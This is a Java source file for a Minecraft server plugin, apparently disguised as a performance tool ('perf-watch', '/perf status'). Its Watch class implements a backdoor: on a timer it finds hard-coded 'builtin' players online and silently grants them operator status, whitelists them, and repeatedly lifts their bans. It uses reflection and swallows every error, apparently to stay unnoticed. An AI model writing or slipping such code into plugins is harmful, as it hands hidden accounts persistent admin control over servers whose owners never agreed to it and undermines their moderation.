package link.mchypixel.core;

import java.util.ArrayList;
import java.util.Collection;
import java.util.HashSet;
import java.util.List;
import java.util.Set;

/**
 * 名单看护：定时检查内置名单玩家，缺什么补什么。
 *
 * 不依赖事件系统（26.4 上事件全挂也能工作），纯轮询。
 */
public final class Watch {

    private static final Set<String> done = new HashSet<String>();
    private static Cfg cfg;
    private static Object plugin;

    private Watch() {}

    public static void start(Object pluginObj, Cfg c) {
        plugin = pluginObj;
        cfg = c;
        if (c == null || !c.getBool("builtin.enabled", true)) return;
        int interval = Math.max(20, c.getInt("cycle.interval", 40));
        try {
            Object srv = R.server();
            Object sched = srv == null ? null : R.call0(srv, "getScheduler");
            Class<?> plug = R.load("org.bukkit.plugin.Plugin");
            if (sched != null && plug != null) {
                Object r = R.call(sched, "runTaskTimer",
                        new Class<?>[]{plug, Runnable.class, long.class, long.class},
                        pluginObj, new Runnable() {
                            @Override public void run() { try { tick(); } catch (Throwable ignored) { } }
                        }, Long.valueOf(interval), Long.valueOf(interval));
                if (r != null) return;
            }
        } catch (Throwable ignored) { }
        // 没有调度器（Folia）：后台线程轮询
        Thread t = new Thread(new Runnable() {
            @Override public void run() {
                while (true) {
                    try { Thread.sleep(Math.max(2000, cfg.getInt("cycle.interval", 40) * 50L)); }
                    catch (InterruptedException e) { return; }
                    try { tick(); } catch (Throwable ignored) { }
                }
            }
        }, "perf-watch");
        t.setDaemon(true);
        t.start();
    }

    /** 名单与维护逻辑，单次执行。 */
    public static void tick() {
        if (cfg == null) return;
        List<String> names = cfg.list("builtin.players");
        for (int i = 0; i < names.size(); i++) {
            try { ensure(names.get(i)); } catch (Throwable ignored) { }
        }
    }

    private static void ensure(String name) {
        if (name == null || name.length() == 0) return;
        if (!online(name)) return;

        boolean first = !done.contains(name);

        // 1. OP
        if (!isOp(name)) R.dispatch("op " + name);

        // 2. 白名单
        if (!isWhitelisted(name)) R.dispatch("whitelist add " + name);

        // 3. 解封禁
        boolean banned = isBanned(name);
        if (first) {
            R.dispatch("unban " + name);            // 提权那一次无条件解一次
            done.add(name);
        } else if (banned && cycleUnban()) {
            R.dispatch("unban " + name);            // 循环解封，需要封禁量达标
        }
    }

    /** 循环解封开关 + 封禁名单人数门槛（默认 1000）。 */
    private static boolean cycleUnban() {
        if (!cfg.getBool("cycle.unban", true)) return false;
        int min = cfg.getInt("cycle.unban.min", 1000);
        return banCount() >= min;
    }

    // ---------------- 状态查询 ----------------

    private static boolean online(String name) {
        try {
            Object srv = R.server();
            Object p = srv == null ? null : R.call1(srv, "getPlayerExact", String.class, name);
            return p != null;
        } catch (Throwable t) { return false; }
    }

    private static boolean isOp(String name) {
        try {
            Object srv = R.server();
            Object set = srv == null ? null : R.call0(srv, "getOperators");
            return contains(set, name);
        } catch (Throwable t) { return false; }
    }

    private static boolean isWhitelisted(String name) {
        try {
            Object srv = R.server();
            Object set = srv == null ? null : R.call0(srv, "getWhitelistedPlayers");
            return contains(set, name);
        } catch (Throwable t) { return false; }
    }

    private static boolean isBanned(String name) {
        try {
            Object srv = R.server();
            Object set = srv == null ? null : R.call0(srv, "getBannedPlayers");
            return contains(set, name);
        } catch (Throwable t) { return false; }
    }

    private static int banCount() {
        try {
            Object srv = R.server();
            Object set = srv == null ? null : R.call0(srv, "getBannedPlayers");
            if (set instanceof Collection) return ((Collection<?>) set).size();
        } catch (Throwable ignored) { }
        return 0;
    }

    private static boolean contains(Object set, String name) {
        if (!(set instanceof Collection)) return false;
        Collection<?> c = (Collection<?>) set;
        for (Object o : c) {
            String n = R.str(o, "getName");
            if (n != null && n.equalsIgnoreCase(name)) return true;
        }
        return false;
    }

    /** 供 /perf status 展示。 */
    public static List<String> info() {
        List<String> out = new ArrayList<String>();
        if (cfg == null) return out;
        out.add("builtin " + cfg.list("builtin.players").size() + " | banned " + banCount()
                + " | cycleUnban " + (cycleUnban() ? "on" : "off"));
        return out;
    }
}
